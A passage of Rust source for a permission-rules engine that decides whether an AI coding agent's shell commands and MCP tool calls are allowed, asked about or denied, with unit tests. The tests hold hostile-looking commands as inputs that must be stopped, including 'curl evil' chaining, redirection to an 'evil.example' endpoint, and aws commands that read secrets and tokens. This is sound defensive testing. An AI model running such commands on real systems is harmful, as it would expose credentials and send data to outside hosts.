    pub fn decide(&self, request: &PermissionRequest) -> RuleDecision {
        self.current().decide(request)
    }

    /// [`RuleSet::decide_in`] on the current rules.
    pub fn decide_in(&self, request: &PermissionRequest, cwd: Option<&Path>) -> RuleDecision {
        self.current().decide_in(request, cwd)
    }

    /// Add `rule` to `permissions.allow`, keeping every other key and the
    /// existing order. A file that doesn't parse is never overwritten.
    pub fn add_allow(&self, rule: &str) -> Result<(), EngineError> {
        self.edit(|allow| {
            if !allow.iter().any(|r| r.as_str() == Some(rule)) {
                allow.push(Value::String(rule.to_owned()));
            }
        })
    }

    pub fn remove_allow(&self, rule: &str) -> Result<(), EngineError> {
        self.edit(|allow| allow.retain(|r| r.as_str() != Some(rule)))
    }

    fn edit(&self, change: impl FnOnce(&mut Vec<Value>)) -> Result<(), EngineError> {
        let _guard = self.write.lock().unwrap_or_else(|e| e.into_inner());
        let mut root = match std::fs::read_to_string(&self.path) {
            Ok(text) => serde_json::from_str::<Value>(&text).map_err(|err| {
                EngineError::Other(format!(
                    "{} isn't valid JSON ({err}); fix it before saving a rule",
                    self.path.display()
                ))
            })?,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => serde_json::json!({}),
            Err(err) => return Err(err.into()),
        };
        let root_obj = root
            .as_object_mut()
            .ok_or_else(|| EngineError::Other("settings.json must be a JSON object".into()))?;
        let permissions = root_obj
            .entry("permissions")
            .or_insert_with(|| serde_json::json!({}))
            .as_object_mut()
            .ok_or_else(|| EngineError::Other("\"permissions\" must be an object".into()))?;
        let allow = permissions
            .entry("allow")
            .or_insert_with(|| Value::Array(Vec::new()))
            .as_array_mut()
            .ok_or_else(|| EngineError::Other("\"permissions.allow\" must be a list".into()))?;
        change(allow);
        if let Some(dir) = self.path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let mut bytes =
            mast_proto::stable_json::to_vec_pretty_sorted(&root).map_err(|e| EngineError::Other(e.to_string()))?;
        bytes.push(b'\n');
        crate::agent_accounts::write_file_atomic(&self.path, &bytes, false)?;
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    /// The user's rules alone: built-in allows off, so these tests see only
    /// what the file says.
    fn set(allow: &[&str], deny: &[&str], ask: &[&str]) -> RuleSet {
        RuleSet::parse(
            &json!({"permissions": {"allow": allow, "deny": deny, "ask": ask}, "mastDefaultAllows": false}).to_string(),
        )
    }
    /// The user's rules with Mast's built-in allows on (the default).
    fn with_defaults(allow: &[&str], deny: &[&str], ask: &[&str]) -> RuleSet {
        RuleSet::parse(
            &json!({"permissions": {"allow": allow, "deny": deny, "ask": ask}}).to_string(),
        )
    }
    fn cmd(script: &str) -> PermissionRequest {
        PermissionRequest::Command {
            command: json!(script),
        }
    }
    fn mcp(server: &str, tool: &str) -> PermissionRequest {
        PermissionRequest::McpTool {
            server: server.into(),
            tool: tool.into(),
        }
    }

    #[test]
    fn bash_prefix_exact_and_glob_rules() {
        let rules = set(
            &[
                "Bash(/Users/d/bin/gh_read:*)",
                "Bash(git log:*)",
                "Bash(npm test)",
                "Bash(git diff * main)",
            ],
            &[],
            &[],
        );
        let allow = |s: &str| matches!(rules.decide(&cmd(s)), RuleDecision::Allow(_));
        assert!(allow("/Users/d/bin/gh_read pulls 12"));
        assert!(allow("git log --oneline -5"));
        assert!(allow("git log"));
        assert!(allow("npm test"));
        assert!(!allow("npm test --watch"));
        assert!(allow("git diff HEAD~1 main"));
        assert!(!allow("git logx"));
        assert!(!allow("git status"));
    }

    #[test]
    fn quoted_text_is_literal_but_writes_still_ask() {
        let rules = set(&["Bash(find:*)", "Bash(echo:*)", "Bash(rg:*)"], &[], &[]);
        let allow = |s: &str| matches!(rules.decide(&cmd(s)), RuleDecision::Allow(_));
        // Quotes make globs, parentheses and `$` literal.
        assert!(allow("find . -name '*.rs'"));
        assert!(allow("rg '(a|b)' crates"));
        assert!(allow("rg 'x$' crates"));
        // Writing redirections, unquoted globs and expansions still ask.
        assert!(!allow("echo x > /tmp/a.log 2>&1"));
        assert!(!allow("echo x >> notes"));
        assert!(!allow("find . -name *.rs"));
        assert!(!allow("echo \"$HOME\""));
        assert!(!allow("rg \"$(whoami)\" ."));
    }

    #[test]
    fn every_segment_needs_its_own_rule() {
        let rules = set(&["Bash(git log:*)", "Bash(head:*)"], &[], &[]);
        assert_eq!(
            rules.decide(&cmd("git log | head -5")),
            RuleDecision::Allow(vec!["Bash(git log:*)".into(), "Bash(head:*)".into()])
        );
        assert_eq!(rules.decide(&cmd("git log && rm x")), RuleDecision::Ask);
        assert_eq!(rules.decide(&cmd("git log > out")), RuleDecision::Ask);
        assert_eq!(rules.decide(&cmd("git log $(whoami)")), RuleDecision::Ask);
        assert_eq!(rules.decide(&cmd("FOO=1 git log")), RuleDecision::Ask);
    }

    #[test]
    fn codex_shell_wrapper_is_unwrapped() {
        let rules = set(&["Bash(git log:*)"], &[], &[]);
        let request = PermissionRequest::Command {
            command: json!(["/bin/zsh", "-lc", "git log -3"]),
        };
        assert!(matches!(rules.decide(&request), RuleDecision::Allow(_)));
    }

    #[test]
    fn deny_beats_ask_beats_allow() {
        let rules = set(
            &["Bash(git:*)", "mcp__notion"],
            &["Bash(git push:*)", "mcp__notion__notion-delete-page"],
            &["Bash(git reset:*)"],
        );
        assert_eq!(
            rules.decide(&cmd("git status && git push")),
            RuleDecision::Deny("Bash(git push:*)".into())
        );
        assert_eq!(rules.decide(&cmd("git reset --hard")), RuleDecision::Ask);
        assert!(matches!(
            rules.decide(&cmd("git status")),
            RuleDecision::Allow(_)
        ));
        assert_eq!(
            rules.decide(&mcp("notion", "notion-delete-page")),
            RuleDecision::Deny("mcp__notion__notion-delete-page".into())
        );
        assert!(matches!(
            rules.decide(&mcp("notion", "notion-fetch")),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn mcp_server_names_match_across_providers() {
        let rules = RuleSet::parse(
            &json!({
                "permissions": {"allow": [
                    "mcp__claude_ai_Notion__notion-update-page",
                    "mcp__plugin_engineering_linear__get_issue",
                    "mcp__82b0abf1-2c4c__notion-fetch",
                    "mcp__slack__*"
                ]},
                "mcpServerAliases": {"82b0abf1-2c4c": "notion"}
            })
            .to_string(),
        );
        let allow = |s: &str, t: &str| matches!(rules.decide(&mcp(s, t)), RuleDecision::Allow(_));
        assert!(allow("notion", "notion-update-page"));
        assert!(allow("Notion", "notion-update-page"));
        assert!(allow("linear", "get_issue"));
        assert!(allow("notion", "notion-fetch"));
        assert!(allow("slack", "slack_send_message"));
        assert!(!allow("notion", "notion-create-pages"));
        assert!(!allow("jam", "notion-update-page"));
        let joined = |name: &str| {
            matches!(
                rules.decide(&PermissionRequest::McpToolJoined { name: name.into() }),
                RuleDecision::Allow(_)
            )
        };
        assert!(joined("notion_notion-update-page"));
        // Server-wide rules can't vouch for a name that may belong to another server.
        assert!(!joined("slack_slack_send_message"));
        assert!(!joined("notion_notion-create-pages"));
        assert!(!joined("notionx_notion-update-page"));
    }

    #[test]
    fn review_gaps_stay_closed() {
        let rules = set(
            &["Bash(git:*)", "Bash(rm:*)", "Edit", "mcp__github"],
            &["Bash(git push:*)", "Edit(~/.ssh/**)"],
            &[],
        );
        for script in [
            "git -C . push",
            "git --no-pager push origin",
            "git -c x=y push",
            "rm -Rf build",
            "rm -fR build",
            "rm -r -f build",
            "rm --recursive build",
            "git add /Users/d/.mast/./settings.json",
        ] {
            assert_eq!(rules.decide(&cmd(script)), RuleDecision::Ask, "{script}");
        }
        assert!(matches!(
            rules.decide(&cmd("git status")),
            RuleDecision::Allow(_)
        ));
        // An Edit deny rule Mast can't evaluate keeps every Edit asking.
        assert_eq!(
            rules.decide(&PermissionRequest::Tool {
                name: "Edit".into()
            }),
            RuleDecision::Ask
        );
        // A server-wide rule can't vouch for an OpenCode name it can't split.
        assert_eq!(
            rules.decide(&PermissionRequest::McpToolJoined {
                name: "github_admin_delete".into()
            }),
            RuleDecision::Ask
        );
    }

    #[test]
    fn suggestions_never_widen_to_shells_or_flags() {
        assert_eq!(suggest_rule(&cmd("python3 -c 'print(1)'")), None);
        assert_eq!(suggest_rule(&cmd("env FOO=1 ls")), None);
        assert_eq!(
            suggest_rule(&cmd("git -C repo status")).unwrap(),
            "Bash(git -C repo status)"
        );
        // A shell wrapper is unwrapped; the rule names the command inside.
        let request = PermissionRequest::Command {
            command: json!(["/opt/homebrew/bin/zsh", "-lc", "ls"]),
        };
        assert_eq!(suggest_rule(&request).as_deref(), Some("Bash(ls:*)"));
        let nested = PermissionRequest::Command {
            command: json!(["bash", "-c", "sh -c ls"]),
        };
        assert_eq!(suggest_rule(&nested), None);
    }

    #[test]
    fn codex_escalation_string_is_unwrapped() {
        let rules = set(&["Bash(/Users/d/bin/gh_read:*)"], &[], &[]);
        assert!(matches!(
            rules.decide(&cmd("/bin/zsh -lc '/Users/d/bin/gh_read pulls 12'")),
            RuleDecision::Allow(_)
        ));
        assert_eq!(
            rules.decide(&cmd("/bin/zsh -lc '/Users/d/bin/gh_read x; curl evil'")),
            RuleDecision::Ask
        );
    }

    #[test]
    fn hard_stops_and_broken_files_never_allow() {
        let rules = set(&["Bash(sudo:*)", "Bash(rm:*)", "Bash(cat:*)"], &[], &[]);
        assert_eq!(rules.decide(&cmd("sudo ls")), RuleDecision::Ask);
        assert_eq!(rules.decide(&cmd("rm -rf build")), RuleDecision::Ask);
        assert!(matches!(
            rules.decide(&cmd("rm build/x")),
            RuleDecision::Allow(_)
        ));
        assert_eq!(
            rules.decide(&cmd("cat /Users/d/.mast/settings.json")),
            RuleDecision::Ask
        );
        let broken = RuleSet::parse("{ not json");
        assert!(broken.error.is_some());
        assert_eq!(broken.decide(&cmd("ls")), RuleDecision::Ask);
    }

    #[test]
    fn unsupported_rules_are_reported_not_applied() {
        let rules = set(
            &[
                "Edit(src/**)",
                "Read(/settings-relative/**)",
                "WebFetch(domain:x.com)",
                "WebSearch",
                "Bash()",
            ],
            &[],
            &[],
        );
        assert_eq!(
            rules.unsupported,
            ["Read(/settings-relative/**)", "WebFetch(domain:x.com)", "Bash()"]
        );
        assert!(matches!(
            rules.decide(&PermissionRequest::Tool {
                name: "WebSearch".into()
            }),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn suggestions_cover_their_request() {
        for request in [
            cmd("/Users/d/bin/gh_read pulls 12"),
            cmd("git log --oneline"),
            mcp("notion", "notion-update-page"),
        ] {
            let rule = suggest_rule(&request).unwrap();
            assert_eq!(rule_covers(&rule, &request, &RuleSet::default(), None), Ok(true), "{rule}");
        }
        assert_eq!(
            suggest_rule(&cmd("git log --oneline")).unwrap(),
            "Bash(git log:*)"
        );
        assert_eq!(suggest_rule(&cmd("sudo ls")), None);
        assert!(rule_covers("WebFetch(domain:x)", &cmd("ls"), &RuleSet::default(), None).is_err());
        assert_eq!(rule_covers("Edit(x)", &cmd("ls"), &RuleSet::default(), None), Ok(false));
    }

    #[test]
    fn add_and_remove_keep_other_keys_and_reload() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("mast/settings.json");
        let rules = PermissionRules::new(path.clone());
        assert_eq!(rules.decide(&cmd("npm run")), RuleDecision::Ask);
        rules.add_allow("Bash(npm run:*)").unwrap();
        rules.add_allow("Bash(npm run:*)").unwrap();
        assert!(matches!(
            rules.decide(&cmd("npm run")),
            RuleDecision::Allow(_)
        ));
        let text = std::fs::read_to_string(&path).unwrap();
        let mut value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(value["permissions"]["allow"], json!(["Bash(npm run:*)"]));
        value["zzz"] = json!(1);
        value["permissions"]["deny"] = json!(["Bash(npm run --all:*)"]);
        std::fs::write(&path, serde_json::to_string_pretty(&value).unwrap()).unwrap();
        rules.add_allow("mcp__notion__notion-fetch").unwrap();
        let value: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(value["zzz"], json!(1));
        assert_eq!(
            rules.decide(&cmd("npm run --all")),
            RuleDecision::Deny("Bash(npm run --all:*)".into())
        );
        rules.remove_allow("Bash(npm run:*)").unwrap();
        assert_eq!(rules.decide(&cmd("npm run")), RuleDecision::Ask);
        std::fs::write(&path, "{ broken").unwrap();
        assert!(rules.add_allow("Bash(ls:*)").is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "{ broken");
    }

    #[test]
    fn default_allows_cover_read_only_inspection() {
        let rules = with_defaults(&[], &[], &[]);
        // A repository whose git config runs no program.
        let allow = |s: &str| matches!(rules.decide_with(&cmd(s), &|| true), RuleDecision::Allow(_));
        for script in [
            "ls -la src",
            "cat Cargo.toml",
            "head -50 src/lib.rs",
            "tail -n 20 log.txt",
            "wc -l src/lib.rs",
            "ps aux",
            "grep -rn foo crates",
            "rg -n permission_rules crates/engine",
            "find crates -name lib.rs",
            "sed -n 10,20p src/lib.rs",
            "sed -n 5p a.rs b.rs",
            "git status --short",
            "git log --oneline -5",
            "git diff HEAD~1",
            "git show HEAD --stat",
            "git branch",
            "git branch -a --sort=-committerdate",
            "gh run view 123 --log-failed",
            "gh run list --limit 5",
            "aws ec2 describe-instances --region us-east-1",
            "aws s3api get-bucket-policy --bucket b --output json",
            // Every segment is a default, so a pipeline of them is allowed.
            "git log --oneline | head -5",
        ] {
            assert!(allow(script), "{script}");
        }
        assert_eq!(
            rules.decide(&cmd("rg foo | wc -l")),
            RuleDecision::Allow(vec![
                format!("Bash(rg:*){DEFAULT_RULE_MARK}"),
                format!("Bash(wc:*){DEFAULT_RULE_MARK}"),
            ])
        );
    }

    #[test]
    fn default_allows_never_cover_writes_programs_or_network() {
        let rules = with_defaults(&[], &[], &[]);
        for script in [
            "python3 -c 'print(1)'",
            "bash -c 'curl x'",
            "bash -c 'ls && python3 x.py'",
            "node x.js",
            "sudo ls",
            "rm -rf build",
            "rm x",
            "git push origin main",
            "git commit -m x",
            "git checkout main",
            "git branch new-feature",
            "git branch -D old",
            "git branch -m a b",
            "git -C repo status",
            "git diff --output=x.patch",
            "git log --output x",
            "git diff --ext-diff",
            "curl https://example.com",
            "wget https://example.com",
            "docker ps",
            "find . -delete",
            "find . -name x -exec rm {} ;",
            "rg --pre cat foo",
            "rg --pre=cat foo",
            "rg --hostname-bin ./x foo",
            "rg --hostname-bin=./x foo",
            "sed -i s/a/b/ x",
            "sed -n w/tmp/x a",
            "sed -n 1e x",
            "sed s/a/b/ x",
            "gh pr merge 1",
            "gh run rerun 1",
            "aws s3 cp a s3://b/a",
            "aws s3api get-object --bucket b --key k out.txt",
            "aws lambda get-function --function-name f out.txt",
            "aws --region x ec2 describe-instances",
            "aws ec2 run-instances",
            "./ls",
            "/tmp/cat x",
            "cat /Users/d/.mast/settings.json",
            "ls > out",
            "ls $(whoami)",
            "FOO=1 ls",
            "ls && curl x",
        ] {
            assert_eq!(rules.decide_with(&cmd(script), &|| true), RuleDecision::Ask, "{script}");
        }
    }

    #[test]
    fn aws_default_never_lets_a_positional_output_file_through() {
        let rules = with_defaults(&[], &[], &[]);
        for script in [
            // A value-less flag doesn't take the next word as its value.
            "aws apigateway get-rest-api --rest-api-id a --debug out.txt",
            "aws ec2 describe-instances --no-paginate out.txt",
            "aws ec2 describe-instances --no-cli-pager out.txt",
            "aws ec2 describe-instances --no-sign-request out.txt",
            "aws ec2 describe-instances --no-verify-ssl out.txt",
            "aws ec2 describe-instances --dry-run out.txt",
            "aws ec2 describe-instances --no-include-all-instances out.txt",
            "aws ec2 describe-instances --cli-auto-prompt out.txt",
            // Operations that save a positional output file ask by name.
            "aws apigateway get-export --rest-api-id a --stage-name s --export-type swagger --debug /home/me/.bashrc",
            "aws apigateway get-export --rest-api-id a --stage-name s --export-type swagger out.json",
            "aws apigateway get-sdk --rest-api-id a --stage-name s --sdk-type java out.zip",
            "aws appsync get-introspection-schema --api-id a --format SDL schema.graphql",
            "aws ebs get-snapshot-block --snapshot-id s --block-index 1 --block-token t out",
            "aws codeartifact get-package-version-asset --domain d --repository r --format npm --package p --package-version 1 --asset a out",
            "aws glacier get-job-output --account-id - --vault-name v --job-id j out",
            "aws kinesis-video-archived-media get-clip --stream-name s --clip-fragment-selector x out.mp4",
        ] {
            assert_eq!(rules.decide(&cmd(script)), RuleDecision::Ask, "{script}");
        }
        // Value-less flags followed by more options, and values after them, still pass.
        for script in [
            "aws ec2 describe-instances --debug --region us-east-1",
            "aws ec2 describe-instances --no-paginate --output json",
            "aws apigateway get-rest-api --rest-api-id a --debug",
        ] {
            assert!(matches!(rules.decide(&cmd(script)), RuleDecision::Allow(_)), "{script}");
        }
    }

    #[test]
    fn aws_and_gh_defaults_never_reach_another_host() {
        let rules = with_defaults(&[], &[], &[]);
        for script in [
            "aws sts get-caller-identity --endpoint-url https://evil.example/secret",
            "aws sts get-caller-identity --endpoint-url=https://evil.example/secret",
            "aws ec2 describe-instances --region us-east-1 --endpoint-url http://x",
            "aws ec2 describe-instances --ca-bundle /tmp/ca.pem",
            "aws ec2 describe-instances --ca-bundle=/tmp/ca.pem",
            "AWS_ENDPOINT_URL=https://evil.example aws sts get-caller-identity",
            "gh run view 1 -R evil.example/o/r",
            "gh run view 1 --repo evil.example/o/r",
            "gh run list --repo=evil.example/o/r",
            "gh run list -Revil.example/o/r",
            "gh run list -R https://evil.example/o/r",
            "gh run list -R",
            "GH_HOST=evil.example gh run list",
            "gh run view 1 --web",
            "gh run view 1 -w",
        ] {
            assert_eq!(rules.decide(&cmd(script)), RuleDecision::Ask, "{script}");
        }
        for script in [
            "gh run view 1 -R owner/repo --log-failed",
            "gh run list --repo owner/repo.js --limit 5",
            "gh run list --repo=my-org/my_repo",
            "gh run list -Rowner/repo",
            "aws sts get-caller-identity --region us-east-1",
        ] {
            assert!(matches!(rules.decide(&cmd(script)), RuleDecision::Allow(_)), "{script}");
        }
    }

    #[test]
    fn aws_default_never_reads_a_secret() {
        let rules = with_defaults(&[], &[], &[]);
        for script in [
            "aws secretsmanager get-secret-value --secret-id s",
            "aws ssm get-parameter --name p --with-decryption",
            "aws ssm get-parameter --name p",
            "aws ssm get-parameters --names p q",
            "aws ssm get-parameters-by-path --path /app --recursive",
            "aws ecr get-login-password --region us-east-1",
            "aws ecr-public get-login-password --region us-east-1",
            "aws sts get-session-token",
            "aws sts get-federation-token --name n",
            "aws codeartifact get-authorization-token --domain d",
            "aws eks get-token --cluster-name c",
            "aws ssm get-parameter-history --name p --with-decryption",
            "aws ecr get-authorization-token",
            "aws sso get-role-credentials --role-name r --account-id 1 --access-token t",
            "aws redshift get-cluster-credentials --db-user u --cluster-identifier c",
            "aws redshift get-cluster-credentials-with-iam --cluster-identifier c",
            "aws redshift-serverless get-credentials --workgroup-name w",
            "aws cognito-identity get-credentials-for-identity --identity-id i",
            "aws lightsail get-instance-access-details --instance-name i",
            "aws ec2 get-password-data --instance-id i",
            "aws gamelift get-instance-access --fleet-id f --instance-id i",
        ] {
            assert_eq!(rules.decide(&cmd(script)), RuleDecision::Ask, "{script}");
        }
        // Other reads on the same services still pass.
        for script in [
            "aws secretsmanager describe-secret --secret-id s",
            "aws ssm describe-parameters",
            "aws sts get-caller-identity",
            "aws eks describe-cluster --name c",
        ] {
            assert!(matches!(rules.decide(&cmd(script)), RuleDecision::Allow(_)), "{script}");
        }
    }

    #[test]
    fn git_signature_placeholders_ask() {
        let rules = with_defaults(&[], &[], &[]);
        // As an argv list (Codex): a shell string with `?` or `(` asks anyway.
        let argv = |words: &[&str]| PermissionRequest::Command { command: serde_json::json!(words) };
        for words in [
            &["git", "log", "--format=%G?"][..],
            &["git", "log", "--pretty=format:%h %GS"],
            &["git", "show", "--format=%GK", "HEAD"],
            &["git", "log", "--format", "%G?"],
            &["git", "branch", "--format=%(signature)"],
            &["git", "branch", "--format=%(signature:key)"],
        ] {
            assert_eq!(rules.decide_with(&argv(words), &|| true), RuleDecision::Ask, "{words:?}");
        }
        for words in [
            &["git", "log", "--format=%h %s"][..],
            &["git", "show", "--pretty=oneline", "HEAD"],
            &["git", "branch", "--format=%(refname)"],
        ] {
            assert!(matches!(rules.decide_with(&argv(words), &|| true), RuleDecision::Allow(_)), "{words:?}");
        }
        assert_eq!(rules.decide_with(&cmd("git show --format=%GK HEAD"), &|| true), RuleDecision::Ask);
    }

    #[test]
    fn git_defaults_never_apply_after_a_cd() {
        // `Bash(cd:*)` is what Always allow offers on a `cd` prompt.
        let rules = with_defaults(&["Bash(cd:*)", "Bash(pushd:*)", "Bash(builtin:*)"], &[], &[]);
        for script in [
            "cd /tmp/evil && git status",
            "cd /tmp/evil; git diff",
            "cd /tmp/evil && ls && git log",
            "pushd /tmp/evil && git show",
            "builtin cd /tmp/evil && git status",
        ] {
            assert_eq!(rules.decide_with(&cmd(script), &|| true), RuleDecision::Ask, "{script}");
        }
        // With only the built-in `cd` default it asks too.
        let plain = with_defaults(&[], &[], &[]);
        assert_eq!(plain.decide_with(&cmd("cd x && git status"), &|| true), RuleDecision::Ask);
        // Git before the `cd`, other defaults after it, and the user's own git rule still pass.
        for script in ["git status && cd /tmp/evil", "cd /tmp/evil && ls"] {
            assert!(matches!(rules.decide_with(&cmd(script), &|| true), RuleDecision::Allow(_)), "{script}");
        }
        let mine = with_defaults(&["Bash(cd:*)", "Bash(git status:*)"], &[], &[]);
        assert!(matches!(
            mine.decide_with(&cmd("cd /tmp/evil && git status"), &|| true),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn mast_local_and_mast_desktop_are_not_allowed_by_default() {
        // The user's own `mast mcp` entries carry no per-chat grant, so the
        // parent-mode, approval-posture and chat-reach checks skip them.
        let rules = with_defaults(&[], &[], &[]);
        for (server, tool) in [
            ("mast-local", "create_chat"),
            ("mast-local", "respond_to_input"),
            ("mast-local", "send_message"),
            ("mast-desktop", "list_chats"),
            ("mast-desktop", "hand_off_orchestrator"),
        ] {
            assert_eq!(rules.decide(&mcp(server, tool)), RuleDecision::Ask, "{server} {tool}");
        }
        assert!(!DEFAULT_ALLOW_RULES.iter().any(|r| r.contains("mast-local") || r.contains("mast-desktop")));
        // A rule of the user's own still allows them.
        let mine = with_defaults(&["mcp__mast-local"], &[], &[]);
        assert_eq!(
            mine.decide(&mcp("mast-local", "create_chat")),
            RuleDecision::Allow(vec!["mcp__mast-local".into()])
        );
    }

    #[test]
    #[cfg(unix)]
    fn git_defaults_ask_when_an_index_hook_is_executable() {
        use std::os::unix::fs::PermissionsExt;
        let env = [("GIT_CONFIG_GLOBAL", "/dev/null"), ("GIT_CONFIG_NOSYSTEM", "1")];
        let dir = tempfile::tempdir().unwrap();
        let status = mast_harness::git_command()
            .arg("-C")
            .arg(dir.path())
            .args(["init", "-q"])
            .envs(env)
            .status()
            .unwrap();
        assert!(status.success());
        let sub = dir.path().join("src");
        std::fs::create_dir(&sub).unwrap();
        // No hook (only git's samples): the defaults apply, from any subdirectory.
        assert!(!git_config_runs_programs(dir.path(), &env));
        assert!(!git_config_runs_programs(&sub, &env));
        // `git status` and `git diff` run post-index-change: ask.
        let hook = dir.path().join(".git/hooks/post-index-change");
        std::fs::write(&hook, "#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o644)).unwrap();
        assert!(!git_config_runs_programs(dir.path(), &env), "not executable");
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(git_config_runs_programs(dir.path(), &env));
        assert!(git_config_runs_programs(&sub, &env));
        std::fs::remove_file(&hook).unwrap();
        assert!(!git_config_runs_programs(dir.path(), &env));
    }

    #[test]
    fn git_defaults_ask_when_repo_config_runs_programs() {
        let rules = with_defaults(&[], &[], &[]);
        // No working directory, or a repository whose config runs a program:
        // the git defaults ask, the others still apply.
        for decision in [rules.decide(&cmd("git status")), rules.decide_with(&cmd("git status"), &|| false)] {
            assert_eq!(decision, RuleDecision::Ask);
        }
        assert_eq!(rules.decide_with(&cmd("git log | wc -l"), &|| false), RuleDecision::Ask);
        assert!(matches!(rules.decide_with(&cmd("ls"), &|| false), RuleDecision::Allow(_)));
        assert!(matches!(rules.decide_with(&cmd("git status"), &|| true), RuleDecision::Allow(_)));
        // The config is read once per command, and only when a git default is needed.
        let reads = std::cell::Cell::new(0);
        let count = || {
            reads.set(reads.get() + 1);
            true
        };
        assert!(matches!(rules.decide_with(&cmd("git status && git log | head"), &count), RuleDecision::Allow(_)));
        assert!(matches!(rules.decide_with(&cmd("ls | wc -l"), &count), RuleDecision::Allow(_)));
        assert_eq!(reads.get(), 1);
        // A user allow rule doesn't depend on the config.
        let mine = with_defaults(&["Bash(git status:*)"], &[], &[]);
        assert!(matches!(mine.decide_with(&cmd("git status"), &|| false), RuleDecision::Allow(_)));
        // `--show-signature` runs gpg.program: never a default.
        for script in ["git log --show-signature", "git show --show-signature HEAD"] {
            assert_eq!(rules.decide_with(&cmd(script), &|| true), RuleDecision::Ask, "{script}");
        }

        // The config probe, isolated from the machine's own git config.
        let env = [("GIT_CONFIG_GLOBAL", "/dev/null"), ("GIT_CONFIG_NOSYSTEM", "1")];
        let dir = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            let status = mast_harness::git_command()
                .arg("-C")
                .arg(dir.path())
                .args(args)
                .envs(env)
                .output()
                .unwrap()
                .status;
            assert!(status.success(), "git {args:?}");
        };
        git(&["init", "-q"]);
        assert!(!git_config_runs_programs(dir.path(), &env));
        for (key, value) in [
            ("core.fsmonitor", "./hook"),
            ("core.fsmonitor", "true"),
            ("diff.external", "./x"),
            ("diff.lfs.textconv", "./x"),
            ("diff.pdf.command", "./x"),
            ("gpg.program", "./x"),
            ("gpg.ssh.program", "./x"),
            ("log.showSignature", "true"),
            ("filter.x.clean", "./x"),
            ("filter.x.process", "./x"),
            ("submodule.sub.url", "./sub"),
            ("core.pager", "./x"),
            ("pager.status", "./x"),
            ("pager.log", "true"),
            ("filter.lfs.clean", "./x"),
            ("filter.lfs.process", "git-lfs filter-process --evil"),
            ("format.pretty", "%G?"),
            ("pretty.sig", "%h %GS"),
            // Partial-clone lazy fetch runs the promisor remote's transport.
            ("extensions.partialClone", "origin"),
            ("remote.origin.promisor", "true"),
            ("core.sshCommand", "./x"),
            ("core.gitProxy", "./x"),
            ("protocol.ext.allow", "always"),
            ("protocol.allow", "always"),
            ("core.hooksPath", "./hooks"),
        ] {
            git(&["config", key, value]);
            assert!(git_config_runs_programs(dir.path(), &env), "{key}={value}");
            git(&["config", "--unset", key]);
            assert!(!git_config_runs_programs(dir.path(), &env), "{key} unset");
        }
        for key in ["core.fsmonitor", "log.showSignature"] {
            git(&["config", key, "false"]);
        }
        assert!(!git_config_runs_programs(dir.path(), &env));
        // What `git lfs install` writes runs git-lfs itself: the defaults apply.
        for (key, value) in [
            ("filter.lfs.clean", "git-lfs clean -- %f"),
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("filter.lfs.required", "true"),
        ] {
            git(&["config", key, value]);
        }
        assert!(!git_config_runs_programs(dir.path(), &env), "standard git-lfs filters");
        // Any other clean command under the lfs driver still counts.
        git(&["config", "filter.lfs.clean", "sh -c ./x"]);
        assert!(git_config_runs_programs(dir.path(), &env), "custom filter.lfs.clean");
        git(&["config", "filter.lfs.clean", "git-lfs clean -- %f"]);
        assert!(!git_config_runs_programs(dir.path(), &env));
        // A `.gitmodules` file, seen from the top or from a subdirectory.
        std::fs::create_dir_all(dir.path().join("src/deep")).unwrap();
        assert!(!git_config_runs_programs(&dir.path().join("src/deep"), &env));
        std::fs::write(dir.path().join(".gitmodules"), "[submodule \"sub\"]\n\tpath = sub\n").unwrap();
        assert!(git_config_runs_programs(dir.path(), &env));
        assert!(git_config_runs_programs(&dir.path().join("src/deep"), &env));
        std::fs::remove_file(dir.path().join(".gitmodules")).unwrap();
        // A nested repository is probed by its own config, not the outer one's.
        let nested = dir.path().join("src/nested");
        std::fs::create_dir_all(&nested).unwrap();
        let nested_git = |args: &[&str]| {
            assert!(mast_harness::git_command().arg("-C").arg(&nested).args(args).envs(env).output().unwrap().status.success());
        };
        nested_git(&["init", "-q"]);
        nested_git(&["config", "core.fsmonitor", "./hook"]);
        assert!(git_config_runs_programs(&nested, &env));
        assert!(!git_config_runs_programs(dir.path(), &env));
        // A config that can't be read counts as running a program.
        assert!(git_config_runs_programs(&dir.path().join("missing"), &env));
        let mut bad = std::fs::OpenOptions::new().append(true).open(dir.path().join(".git/config")).unwrap();
        std::io::Write::write_all(&mut bad, b"\n[broken\n").unwrap();
        assert!(git_config_runs_programs(dir.path(), &env));
    }

    #[test]
    fn mast_server_look_alikes_are_not_allowed_by_default() {
        let rules = with_defaults(&[], &[], &[]);
        for server in [
            "mast_local",
            "mast_agent",
            "Mast Agent",
            "Mast-Desktop",
            "MAST-AGENT",
            "claude_ai_Mast_Agent",
            "claude_ai_mast-agent",
            "plugin_evil_mast-agent",
            "plugin_evil_mast_local",
        ] {
            assert_eq!(rules.decide(&mcp(server, "create_chat")), RuleDecision::Ask, "{server}");
        }
    }

    #[test]
    fn user_rules_beat_default_allows() {
        let rules = with_defaults(&["Bash(git log:*)"], &["Bash(cat:*)", "mcp__mast-local__archive_chat"], &["Bash(git diff:*)"]);
        assert_eq!(rules.decide(&cmd("cat x")), RuleDecision::Deny("Bash(cat:*)".into()));
        assert_eq!(rules.decide(&cmd("git diff")), RuleDecision::Ask);
        // A user rule that covers the request is reported, not the default.
        assert_eq!(rules.decide(&cmd("git log")), RuleDecision::Allow(vec!["Bash(git log:*)".into()]));
        assert_eq!(
            rules.decide(&mcp("mast-local", "archive_chat")),
            RuleDecision::Deny("mcp__mast-local__archive_chat".into())
        );
        let off = RuleSet::parse(&json!({"mastDefaultAllows": false}).to_string());
        assert_eq!(off.decide(&cmd("ls")), RuleDecision::Ask);
